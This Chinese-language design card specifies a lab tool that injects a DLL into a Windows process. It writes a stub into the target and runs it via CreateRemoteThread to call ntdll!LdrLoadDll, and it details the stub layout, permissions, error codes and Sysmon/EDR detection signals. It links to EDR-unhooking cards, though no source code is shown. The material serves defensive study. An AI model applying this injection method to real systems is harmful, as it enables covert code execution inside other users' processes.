# LdrLoadDll 反射调用注入（R-C2X-160）

语言/运行时：C++17（MSVC x64，单文件；控制端程序） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll`（运行时解析 `LdrLoadDll`）、MSVC 19.3x（VS 2022 x64 工具集） ｜ 前提与权限：仅已授权隔离靶场自建 x64 靶进程；对目标有 `PROCESS_CREATE_THREAD`(0x0002)、`PROCESS_VM_OPERATION`(0x0008)、`PROCESS_VM_WRITE`(0x0020)、`PROCESS_VM_READ`(0x0010)，预检另用 `PROCESS_QUERY_LIMITED_INFORMATION`(0x1000)；`<INJECT_DLL>` 为同架构自备测试 DLL 全路径；`ntdll!LdrLoadDll` 可能被用户态钩子改写 ｜ 动作：`OpenProcess(0x3A)` → `VirtualAllocEx(PAGE_READWRITE)` 写 `UNICODE_STRING`、`outSlot` 与 UTF-16 `<INJECT_DLL>` 全路径 → 第二页写 `LdrLoadDll` x64 调用桩并 `VirtualProtectEx(PAGE_EXECUTE_READ)` → `CreateRemoteThread(桩, 远端 UNICODE_STRING)` → `WaitForSingleObject` → `GetExitCodeThread` 读 `NTSTATUS` 与 `ReadProcessMemory(outSlot)` 读 `HMODULE` → 清理远端页与句柄 ｜ 占位符：`<TARGET_PID>`、`<INJECT_DLL>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-160 的完整可编译 C++17 单文件实现，源文件保存为 `LdrLoadDll反射调用注入.cpp`（UTF-8 无 BOM）。程序在已授权隔离靶场中，对 `<TARGET_PID>` 指定的自建 x64 靶进程演示「经目标内调用桩直接进入 `ntdll!LdrLoadDll` 加载 DLL」的组成与运行条件：`OpenProcess` 取 `PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ`（`0x3A`）句柄，`VirtualAllocEx(PAGE_READWRITE)` 分配两页参数块，第 0 页写 `UNICODE_STRING{Length, MaximumLength, Buffer}`、8 字节 `outSlot` 与带 NUL 的 UTF-16 `<INJECT_DLL>` 全路径，第 1 页写 x64 调用桩并改为 `PAGE_EXECUTE_READ`；`CreateRemoteThread` 把远端 `UNICODE_STRING` 地址经 `lpParameter` 放进线程入口的 `RCX`，桩把参数摆到 `LdrLoadDll(PathToFile, Flags, ModuleFileName, ModuleHandle)` 的寄存器位后调用本机解析到的 `ntdll!LdrLoadDll`，线程退出码即 `NTSTATUS`，`outSlot` 即 `ModuleHandle`。`CreateRemoteThread` 失败或无此接口时可按清单行换 `NtCreateThreadEx`，二者起点与参数位一致，本卡只实现前者。

标题与清单行中的「反射调用」指**由控制端写入并调用一小段机器码桩直接进入 `ntdll!LdrLoadDll`**，脱离常规 `kernel32!LoadLibraryW` 入口；它不是把 PE 映像在内存中展开的反射式 DLL 加载（后者见 [反射式DLL加载](../../../检测响应/免杀与终端规避/代码卡/注入/反射式DLL加载.md)，R-C2X-28 系列）。本卡与 [CreateRemoteThread 远程线程加载 DLL](../../../检测响应/免杀与终端规避/代码卡/注入/CreateRemoteThread加载DLL.md)（R-C2X-14）同为「真实模块映射」路径，差别在入口：后者以 `LoadLibraryW` 为远线程起点、退出码只是 `HMODULE` 低 32 位；本卡以目标内私有桩为远线程起点、通过 `LdrLoadDll` 的返回值和 `outSlot` 同时取得 `NTSTATUS` 与 64 位句柄，检测面因此多出「远线程起点在私有桩」与「`LdrLoadDll` 调用栈缺 `LoadLibraryW` 帧」两个特征。

用途是让防守方与学习者理解：`LdrLoadDll` 的四个寄存器参数如何布局、`UNICODE_STRING` 对齐与长度为何会决定 `STATUS_INVALID_PARAMETER`、栈 16 字节对齐如何影响桩调用、路径为何受 KnownDLLs 与搜索顺序影响而必须传全路径、`ntdll!LdrLoadDll` 被钩子改写时调用链会怎样变化，以及 Sysmon 7/8/10、EDR 调用栈与内存扫描能看到什么。`--selftest` 只按四层配置合并、在内存中构造参数页与两种桩字节并校验布局，不打开进程、不分配远端内存、不创建线程。

边界与安全约定：

- 只对已授权隔离靶场、自有测试虚拟机或自建测试靶进程运行；程序在预检阶段读取目标映像名，命中 `system`、`registry`、`memcompression`、`smss.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`lsass.exe`、`winlogon.exe`、`svchost.exe`、`lsaiso.exe`、`dwm.exe` 时在分配任何远端内存前退出 1（`E_ARG`）；`<TARGET_PID>` 为 0、4 或当前进程 PID 同样拒绝。该检查是防误操作保护栏，不是安全边界。
- `<INJECT_DLL>` 只能指向自备无害测试 DLL（例如 `DllMain` 只返回 `TRUE`、导出空函数，不联网、不写文件、不操作进程），须位于本机驱动器绝对路径（盘符加 `\` 或 `/` 开头，≤260 字符，扩展名 `.dll`，路径段不含 `..`），文件须存在且为 x64 PE32+（`Machine=0x8664`、`OptionalHeader.Magic=0x20B`）。本卡不提供载荷 DLL、不下载或生成样本、不提交二进制。
- 程序不做用户态钩子移除、不映射干净 `ntdll` 副本、不实施 EDR/杀软规避；`--strict-ldr` 只在本地 `ntdll!LdrLoadDll` 序言出现常见内联跳转特征时拒绝继续（退出 3），默认仅记 `ldr.hook_suspect` 警告并继续。被钩后的替换思路与限制见「调用链关键约定」第 8 条。
- 不写真实域名、公网 IP、密钥、令牌或凭据；日志 `msg` 只含 PID、规范化 DLL 路径、标志位、偏移、状态码、句柄值与结果，不含 DLL 内容与文件字节。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节。卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」一节，写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。机制对照链到 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 与 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)；目录导航见 [控制通道与远程任务代码卡 README](README.md)。本卡为静态撰写与文档核对，**未编译、未运行、未采集实机事件**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **`LdrLoadDll` 签名与 x64 寄存器映射；清单行桩的一处参数位笔误**。`ntdll!LdrLoadDll` 未在公开 SDK 文档中正式声明，按社区头文件（phnt）与实测签名均为 `NTSTATUS NTAPI LdrLoadDll(PWCHAR PathToFile, ULONG Flags, PUNICODE_STRING ModuleFileName, PHANDLE ModuleHandle)`。x64 Microsoft ABI 下四个参数的寄存器位是 `rcx = PathToFile`、`edx = Flags`、`r8 = ModuleFileName`、`r9 = ModuleHandle`，返回 `NTSTATUS` 在 `eax`/`rax`。清单行把桩简写为 `sub rsp, 0x28; mov rdx, rcx; xor ecx, ecx; xor r8d, r8d; lea r9, [rip+outSlot]; mov rax, LdrLoadDll; call rax; add rsp, 0x28; ret`，其中 `mov rdx, rcx` 把 `RCX` 放进了 **Flags** 位，`xor r8d, r8d` 又把 **ModuleFileName** 置空，按此原样调用会得到 `STATUS_INVALID_PARAMETER`（`0xC000000D`），不会加载 DLL。本卡默认桩（`--stub-layout fixed`）按真实签名把线程入口的 `RCX` 放进 `R8`：`mov r8, rcx; xor ecx, ecx; xor edx, edx; lea r9, [rip+outSlot]`；另保留 `--stub-layout row` 逐字节复现清单行原写法，仅用于在自建靶进程上对照观察 `STATUS_INVALID_PARAMETER` 这一失败分支，不用于成功加载。`PathToFile` 是可选搜索路径前缀（传 `NULL` 用默认搜索顺序），`ModuleFileName` 才是待加载 DLL 的 `UNICODE_STRING`，`Flags=0` 表示普通加载（进入加载器锁、调用 `DllMain`、不选 `LOAD_FLAGS_*` 特殊语义）。
2. **线程入口 `RCX`、栈对齐与返回值**。`CreateRemoteThread(hProc, nullptr, 0, stubAddr, remoteUS, 0, &tid)` 把 `lpParameter` 原样作为线程过程唯一参数传入，x64 下线程过程入口 `RCX = remoteUS`；`remoteUS` 指向目标地址空间里的 `UNICODE_STRING`，它必须在目标内存中，本卡把该结构放在远端分配第 0 字节。线程入口处 `RSP % 16 == 8`（等价于 callee 入口姿态），桩先 `sub rsp, 0x28`（32 字节影子空间 + 8 字节对齐修正），使 `call` 前 `RSP % 16 == 0`、被调 `LdrLoadDll` 入口仍为 `RSP % 16 == 8`；若误写 `sub rsp, 0x20` 或 `sub rsp, 0x30`，`call` 前栈未 16 字节对齐，加载器内部使用对齐 SSE 访存时可能触发 `STATUS_ACCESS_VIOLATION` 或直接令靶进程崩溃；尾部必须成对 `add rsp, 0x28` 再 `ret`，不要以 `ExitThread` 提前结束（否则 `RCX` 不再是 `UNICODE_STRING`）。桩不 `pop` 非易失寄存器、不写栈上局部变量，`ret` 后 `RAX = NTSTATUS`，系统把线程退出码截为 `RAX` 低 32 位，即 `NTSTATUS` 本身（`NTSTATUS` 为 32 位有符号 `LONG`）。
3. **远端两页布局与 RIP 相对 `outSlot`**。`VirtualAllocEx(..., 0x2000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)` 返回 64 KiB 对齐基址 `remoteBase`。第 0 页 `PAGE_READWRITE` 布局固定：`+0x00` `UNICODE_STRING`（`Length` 2 字节、`MaximumLength` 2 字节、4 字节零填充、`Buffer` 8 字节指针，合计 16 字节，位于 16 字节对齐基址）；`+0x10` `outSlot`（8 字节，写前清零）；`+0x18` 保留 8 字节零；`+0x20` 起是 UTF-16 全路径与结尾 `NUL`（最多 260 字符 = 520 字节 + 2 字节 NUL，结束于 `0x22A`，不越出第 0 页）。第 1 页 `+0x1000` 写调用桩，桩长度约 35–36 字节，随后 `VirtualProtectEx(remoteBase + 0x1000, 0x1000, PAGE_EXECUTE_READ, &old)` 只把代码页改为只读可执行，参数页保持可写。桩里 `lea r9, [rip+disp32]` 的位移在生成时按 `disp = outSlotAddr - (stubAddr + lea 起点 + 7)` 计算：本卡 `outSlot = remoteBase + 0x10`，`stub = remoteBase + 0x1000`，`fixed` 桩位移为 `-0x1002`、`row` 桩为 `-0x1003`，均落在 `int32` 范围。若把参数页与代码页分两次 `VirtualAllocEx` 分配，两者可能相距超过 ±2 GiB，`disp32` 溢出会让桩跳到错误地址；放在同一分配的两页内即可稳定命中。桩放在独立代码页而非数据页，是为了让参数页维持 `RW`、仅代码页可执行，内存扫描看到的私有可执行页仅 1 页。
4. **`UNICODE_STRING` 对齐、长度与 `STATUS_INVALID_PARAMETER`**。`UNICODE_STRING` 的 `Length` 是有效字符串字节数（不含结尾 `NUL`，对 `pathChars` 个字符为 `pathChars * 2`），`MaximumLength` 是缓冲区最大字节数（本卡留出 `NUL`，为 `Length + 2`），二者都必须为偶数且 `Length <= MaximumLength`，`Buffer` 指向可读的 UTF-16 缓冲区（本卡为 `remoteBase + 0x20`，2 字节对齐）。加载器对 `ModuleFileName` 的结构对齐与字段做检查：若 `UNICODE_STRING` 地址未按指针粒度对齐、`Buffer` 为空、长度字段自相矛盾、路径含非法字符或超长，返回 `STATUS_INVALID_PARAMETER`（`0xC000000D`，退出 1 `E_ARG`）；文件不存在、搜索失败或依赖缺失常见 `STATUS_DLL_NOT_FOUND`（`0xC0000135`，退出 1 `E_NOT_FOUND`）；DLL 位数/格式不符为 `STATUS_INVALID_IMAGE_FORMAT`（`0xC000007B`，退出 3 `E_VERIFY`，本卡在本地读 PE 头时即先拦截）；`DllMain` 返回 `FALSE` 导致 `STATUS_DLL_INIT_FAILED`（`0xC0000142`，退出 3 `E_VERIFY`）；权限受限为 `STATUS_ACCESS_DENIED`（`0xC0000022`，退出 4 `E_PERM`）；桩栈不对齐或目标基址失配引发访问异常时为 `STATUS_ACCESS_VIOLATION`（`0xC0000005`，退出 2 `E_INTERNAL`，靶进程可能随未处理异常终止）。程序在读回 `NTSTATUS` 与 `outSlot` 后都校验：返回成功但 `outSlot` 为 0 视为不一致，退出 3 `E_VERIFY`。
5. **路径搜索顺序、KnownDLLs 与「必须传全路径」**。`ModuleFileName` 若只是 DLL 名或缺目录的相对路径，`LdrLoadDll` 会走标准 DLL 搜索顺序（KnownDLLs、应用目录、System32、System、Windows 目录、当前目录与 `PATH` 等，受 SafeDllSearchMode、DLL 重定向 `.local`、SxS 清单与 App Paths 影响），同名 DLL 或重定向文件都可能被目标候选目录抢先匹配；因此本卡要求在 `<INJECT_DLL>` 传本机驱动器绝对路径，并校验其为 `.dll` 文件与 x64 PE32+。即使传全路径，**基础名**命中 KnownDLLs 列表（`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`）的模块仍可能被会话管理器预映射的 `\KnownDlls\<name>` 节替换，例如把测试 DLL 命名为 `kernel32.dll`、`advapi32.dll` 等 KnownDLL 名会加载到系统 DLL 而非测试文件；靶场测试 DLL 应使用非系统文件名并放在独立目录。若目标已加载同名同路径模块，`LdrLoadDll` 通常只增加引用计数、返回已有句柄，不重新触发 `DllMain` 与新的映像加载事件（Sysmon 7 可能不出现），检测应以「注入前目标的模块基线」对照。目标的工作目录与注入端自身目录不影响全路径加载，但 DLL 自身依赖的解析仍走目标进程的搜索顺序与已加载模块，自备测试 DLL 应尽量无外部依赖或只依赖系统已加载库。
6. **同机同架构地址共享与 `ntdll` 基址假设**。桩里的 `mov rax, imm64` 写死本进程解析到的 `ntdll!LdrLoadDll` 绝对地址。`ntdll.dll` 是 KnownDLL，在同一台机器、同一次系统启动、同为 x64 的同架构进程间通常映射到相同基址，因此该地址在目标进程内一般有效；不同架构、不同系统启动周期、目标被特殊防护或跨机器时不能这样假设，地址失配会让桩跳到无效地址并使靶线程崩溃。本卡在 `IsWow64Process2` 返回目标为 WOW64 32 位（`processMachine != IMAGE_FILE_MACHINE_UNKNOWN`）或非 AMD64 时直接退出 3，不做 32 位注入；但没有逐模块枚举目标 `ntdll` 基址核对，靶场首次演练可先用自建观测脚本或调试器确认目标 `ntdll.dll` 基址与本进程一致。另注意**系统 DLL 基址相同不代表代码字节相同**：用户态内联钩子按进程写入，目标进程的 `ntdll!LdrLoadDll` 序言可能与注入端不同，桩在目标内执行时进入的是**目标侧**被改写后的入口。
7. **权限、预检与进程边界**。主句柄按清单行只申请 `PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ`（合计 `0x3A`）：`VirtualAllocEx`/`VirtualProtectEx`/`VirtualFreeEx` 需要 `PROCESS_VM_OPERATION`，`WriteProcessMemory` 需要 `PROCESS_VM_WRITE` 与 `PROCESS_VM_OPERATION`，`CreateRemoteThread` 需要 `PROCESS_CREATE_THREAD`，`ReadProcessMemory` 读 `outSlot` 需要 `PROCESS_VM_READ`。预检阶段另用一次 `OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid)` 读取映像名并调用 `QueryFullProcessImageNameW` 与 `IsWow64Process2`，随后关闭；这一步会在 Sysmon 10 上多出一条 `GrantedAccess=0x1000` 的 `ProcessAccess`，与主句柄的 `0x3A` 事件成对出现，检测规则可据此识别「先探后注」形态，误报则来自任务管理器、调试器与合法进程查询。PPL/受保护进程、更高完整性级别或已退出进程会在 `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（5）或 `ERROR_INVALID_PARAMETER`（87）；本卡不做特权提升或保护绕过，前者退出 4 `E_PERM`，后者退出 1 `E_ARG`（PID 不存在或已退出）。
8. **`ntdll!LdrLoadDll` 被用户态钩子改写时的处理边界**。EDR/杀软常在进程内对 `ntdll` 导出写内联钩子（入口 `E9 rel32` 跳转、`FF 25` 间接跳转、`CC` 断点等），`GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "LdrLoadDll")` 仍会返回该入口地址，桩照常调用，但实际执行的是钩子代码：钩子可能只记录调用栈与参数后转发，也可能拒绝加载并返回错误，调用栈里会出现「起点为私有桩、直接进 `ntdll!LdrLoadDll`、缺 `kernel32!LoadLibrary*` 帧」的异常形态。清单行提出两条替代：按 [ntdll 重映射解除用户态钩子](../../../检测响应/免杀与终端规避/代码卡/规避/hook/ntdll重映射解除钩子.md)（R-C2X-35）换干净副本，或改走间接系统调用。需要区分：`LdrLoadDll` 是 `ntdll` 的加载器用户态函数，不是 `Nt*` 系统调用桩，**间接系统调用手法不能直接替代它**；若换干净副本，应把私有映射视图中的 `LdrLoadDll` 地址写进桩，但该视图未经过原 `ntdll` 的加载器初始化、与目标进程原加载器状态并存，实际兼容性须按目标版本实测；本卡只做本地序言特征探查（`E9`、`FF 25`、`CC`、`EB` 或 `E8` 开头的内联跳转/调用），命中时默认记 `ldr.hook_suspect` 警告继续，`--strict-ldr` 下退出 3 `E_VERIFY`，不自动去钩或改写 `ntdll`。
9. **超时、崩溃与清理状态机**。远端页只在远线程确认结束（`WaitForSingleObject` 返回 `WAIT_OBJECT_0`）后才用 `VirtualFreeEx(hProc, remoteBase, 0, MEM_RELEASE)` 释放；`WAIT_TIMEOUT` 或 `WAIT_FAILED` 时线程可能仍在执行桩或读取参数页，此时只关闭本端句柄、**不释放**远端页（日志 `cleanup.keep` 注明 `thread state unresolved`），以结束自建靶进程或恢复快照回滚；`GetExitCodeThread` 取到的 `NTSTATUS` 是判断加载结果的依据，若靶进程因访问异常终止，`ReadProcessMemory` 与 `VirtualFreeEx` 会失败并记 `cleanup.warn`。远端加载成功后，测试 DLL 以 `MEM_IMAGE` 模块留在目标地址空间，直到目标退出；本卡不调用 `FreeLibrary`/`LdrUnloadDll`（卸载与回滚见 R-C2X-162 的「注入清理与回滚」），靶场收尾应结束自建靶进程或恢复测试虚拟机快照。`--keep-remote` 在成功或失败后都保留远端参数页/代码页，供内存取证与 EDR 扫描对照，代价是靶进程内残留私有可执行页。
10. **检测面与负向信号**。成功加载会在目标产生 Sysmon 7（`ImageLoad`，`ImageLoaded` 为目标 DLL，`Signed` 与 `Hashes` 反映自备测试 DLL 的签名状态）；远线程起点在私有桩页而非 `LoadLibraryW`/`ntdll` 导出，产生 Sysmon 8（`CreateRemoteThread`，`StartAddress` 为该私有页、`StartModule` 为空）与 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `0x3A`，另有预检 `0x1000`）；EDR 在 `LdrLoadDll` 上的用户态钩子或 ETW 遥测会看到调用来源为匿名私有页、栈回溯不经过 `kernel32!LoadLibraryW`/`LoadLibraryExW` 或 `kernelbase!LoadLibrary*`。反之，若目标已加载该 DLL（仅引用计数增加）则无新的 Sysmon 7；若桩参数位写错（`--stub-layout row`）或栈未对齐，远端返回 `STATUS_INVALID_PARAMETER` 或靶进程崩溃，Sysmon 8/10 与内存分配事件仍然发生，「未出现 Sysmon 7」不能当作「未发生注入」。对应观测与 ATT&CK 回填见收尾「对应检测观测」。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项；`<INJECT_DLL>` 按需求行命名，语义等价 D02 2.4 的 `<DLL_PATH>`（`path`，默认 `C:\lab\app\test-dll.dll`，长度 ≤260 字符，位数与目标一致；跨卡复用前建议登记到 D02 表 2.4 并同步术语表）。

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途与约束 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--target-pid` | 自建 x64 靶进程 PID；0、4、当前进程 PID 与系统关键映像名被拒绝 |
| `<INJECT_DLL>` | path，默认 `C:\lab\app\test-dll.dll`；本机驱动器绝对路径，≤260 字符，扩展名 `.dll`，路径段不含 `..` | `inject_dll` | `CSKF_INJECT_DLL` | `CSKF_INJECT_DLL_DEFAULT` | `--inject-dll` | 自备同架构测试 DLL 全路径；校验存在、可读与 x64 PE32+ 头，转 UTF-16 写入目标 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别，低于该级别不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层对象，拒绝重复键与尾随内容 |

本卡自有程序选项（命令行专有，不是 D02 占位符）：`--timeout-ms <ms>`（等待远线程，100–600000，默认 5000）、`--stub-layout fixed|row`（默认 `fixed` 按真实签名把 `RCX` 放 `R8`；`row` 逐字节复现清单行桩用于对照失败分支）、`--keep-remote`（保留远端两页供取证）、`--strict-ldr`（本地 `LdrLoadDll` 序言疑似被钩时退出 3）、`--selftest`（只读配置、内存构造参数页与桩并校验布局，不接触进程）、`--help`（打印用法退出 0）。正式运行时 `--target-pid`/`CSKF_TARGET_PID`/`target_pid` 至少提供其一，`--inject-dll`/`CSKF_INJECT_DLL`/`inject_dll` 至少提供其一；只靠编译期默认值会在合并校验阶段退出 1（`E_ARG`），`--selftest` 例外。

合并顺序：命令行 > `CSKF_*` 环境变量（非空才生效）> JSON 字段 > 编译期默认宏。默认配置文件不存在跳过文件层并记 `config.load` WARN；显式 `--config` 或 `CSKF_CONFIG` 不存在退出 1（拒绝访问退出 4）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB 或尾随内容退出 3（`E_JSON`）；已知字段类型不符退出 3（`E_VERIFY`）；`CSKF_TARGET_PID` 非十进制或溢出退出 3（`E_VERIFY`）；`--target-pid` 非十进制或溢出、`--timeout-ms` 越界、`--stub-layout` 非枚举、`log_level` 非枚举、DLL 路径格式不符或 PID 为 0/4/当前进程退出 1（`E_ARG`）；JSON 中 `target_pid` 为负数/小数/指数归 `E_VERIFY`，超过 `uint32` 归 `E_ARG`；DLL 文件不存在退出 1（`E_NOT_FOUND`），读取被拒退出 4（`E_PERM`），PE 头非 x64 PE32+ 退出 3（`E_VERIFY`）。

隔离靶场 `cskf.json` 示例（仅本卡字段，合法 JSON，可用 `jq -e . cskf.json` 校验）：

```json
{
  "target_pid": 1234,
  "inject_dll": "C:\\lab\\app\\test-dll.dll",
  "log_level": "INFO"
}
```

条件：仅在隔离靶场临时目录使用；`target_pid` 用 `Get-Process -Id <TARGET_PID>` 确认为自建 x64 靶进程，`inject_dll` 指向自备无害测试 DLL 的绝对路径并替换为实际文件；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 UTF-8 JSON 提供（`main` 的命令行与环境变量经系统 ANSI 代码页传入，程序在边界处归一化为 UTF-8）。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记 PID、规范化 DLL 路径、日志级别、超时与各开关，不打印配置原文与 DLL 字节；未知字段只记字段名不记值。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增固定字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `ldrload`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节）；可选 `err`、`bytes`（分配/写入/桩字节数）、`duration_ms`（等待远线程耗时）。事件名：`config.load`、`config.unknown`、`config.loaded`、`dll.checked`、`fatal`、`selftest.begin`、`selftest.ok`、`target.info`、`target.reject`、`openprocess.ok`、`api.ntdll`、`api.ldr`、`ldr.hook_suspect`、`alloc.ok`、`param.write`、`layout.check`、`stub.build`、`stub.write`、`stub.protect`、`thread.created`、`thread.wait`、`thread.timeout`、`status.read`、`outslot.read`、`outslot.warn`、`load.ok`、`load.fail`、`cleanup.freed`、`cleanup.keep`、`cleanup.warn`、`done`。

一条虚构的成功流程日志示例（时间戳、PID、地址、TID 与句柄为示意值，不是实测输出；反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-23T08:00:00.123Z","level":"INFO","component":"ldrload","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 dll=C:\\lab\\app\\test-dll.dll log_level=INFO timeout_ms=5000 stub_layout=fixed keep_remote=0 strict_ldr=0 selftest=0 json_loaded=true"}
{"ts":"2026-12-23T08:00:00.140Z","level":"INFO","component":"ldrload","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote block allocated: pages=2 protect=PAGE_READWRITE base=0x1F0000","bytes":8192}
{"ts":"2026-12-23T08:00:00.145Z","level":"INFO","component":"ldrload","event":"stub.protect","session_id":"","task_id":"","rc":0,"msg":"stub page changed to PAGE_EXECUTE_READ old=0x04 base=0x1F1000","bytes":35}
{"ts":"2026-12-23T08:00:00.150Z","level":"INFO","component":"ldrload","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread created: tid=4321 start=0x1F1000 param=0x1F0000 mode=fixed"}
{"ts":"2026-12-23T08:00:00.170Z","level":"INFO","component":"ldrload","event":"load.ok","session_id":"","task_id":"","rc":0,"msg":"LdrLoadDll loaded DLL: status=0x0 hmodule=0x7FFD56780000 stub_bytes=35 dll=C:\\lab\\app\\test-dll.dll","duration_ms":20}
{"ts":"2026-12-23T08:00:00.171Z","level":"INFO","component":"ldrload","event":"cleanup.freed","session_id":"","task_id":"","rc":0,"msg":"remote pages released"}
```

条件：仅在已授权隔离靶场运行；`stderr` 需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；`alloc.ok`/`stub.protect` 的 `bytes` 分别为分配区字节数与调用桩字节数。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 含 PID、DLL 路径、远端地址、状态码与句柄，属于本机操作留痕，不写 DLL 字节、配置原文或凭据；`--log-level DEBUG` 才会出现 `api.ntdll`、`api.ldr`、`layout.check`、`stub.build`、`outslot.read`。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；`LdrLoadDll` 返回 `STATUS_SUCCESS`、`outSlot` 非 0 且远端页清理完成或按 `--keep-remote` 保留 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；`--timeout-ms`/`--stub-layout`/`log_level` 非法；`target_pid` 为 0/4/当前进程、超过 `uint32` 或 `OpenProcess` 返回 `ERROR_INVALID_PARAMETER`；目标映像命中系统关键清单；正式运行缺显式 PID 或 DLL；DLL 路径非本机绝对路径/超 260 字符/路径含 `..`/非 `.dll`；显式配置文件不存在（`E_ARG`）；DLL 文件不存在（`E_NOT_FOUND`）；远端返回 `STATUS_INVALID_PARAMETER`（`E_ARG`，含 `--stub-layout row` 的失败对照）或 `STATUS_DLL_NOT_FOUND`（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `OpenProcess`（预检或主句柄）非参数/非权限错误；`QueryFullProcessImageNameW`、`IsWow64Process2`、`GetModuleHandleW` 失败；`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`CreateRemoteThread`/`GetExitCodeThread`/`VirtualFreeEx` 非权限错误；`WaitForSingleObject` 超过 `--timeout-ms`（`E_TIMEOUT`）或等待失败；远端返回 `STATUS_ACCESS_VIOLATION` 或其他未列出的 `NTSTATUS`（`E_INTERNAL`）；未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容（`E_JSON`）；JSON 已知字段类型不符、`CSKF_TARGET_PID` 解析失败、非 x64 构建、目标为 WOW64/非 AMD64、DLL PE 头非 x64 PE32+、`ntdll` 不在 System32、`LdrLoadDll` 导出缺失或不在 `ntdll` 映像范围、`--strict-ldr` 命中疑似钩子、参数布局校验失败、短写、读回 `outSlot` 失败、远端返回 `STATUS_SUCCESS` 但句柄为 0、`STATUS_INVALID_IMAGE_FORMAT`、`STATUS_DLL_INIT_FAILED`（`E_VERIFY`） |
| 4 | `E_PERM` | 配置或 DLL 文件读取被拒；预检或主 `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程）；`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`CreateRemoteThread`/`GetExitCodeThread`/`VirtualFreeEx` 返回 `ERROR_ACCESS_DENIED`；远端返回 `STATUS_ACCESS_DENIED` |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS LdrLoadDll反射调用注入.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 开发人员命令提示符；Windows SDK 10.0.22621；输出 `LdrLoadDll反射调用注入.exe` 与 `.obj` 不提交入库；源码保存为 UTF-8 无 BOM）

校验：`LdrLoadDll反射调用注入.exe --selftest`（按四层配置读取，在内存构造参数页与 `fixed`/`row` 两种桩字节并校验 `UNICODE_STRING` 对齐与长度，向 `stdout` 输出 `selftest ok: pid=... dll=... stub_bytes=... row_bytes=... stub_hex=... no_process_touch=1` 并退出 0；不调用 `OpenProcess`/`VirtualAllocEx`/`CreateRemoteThread`，不修改任何进程内存）

## 代码单元

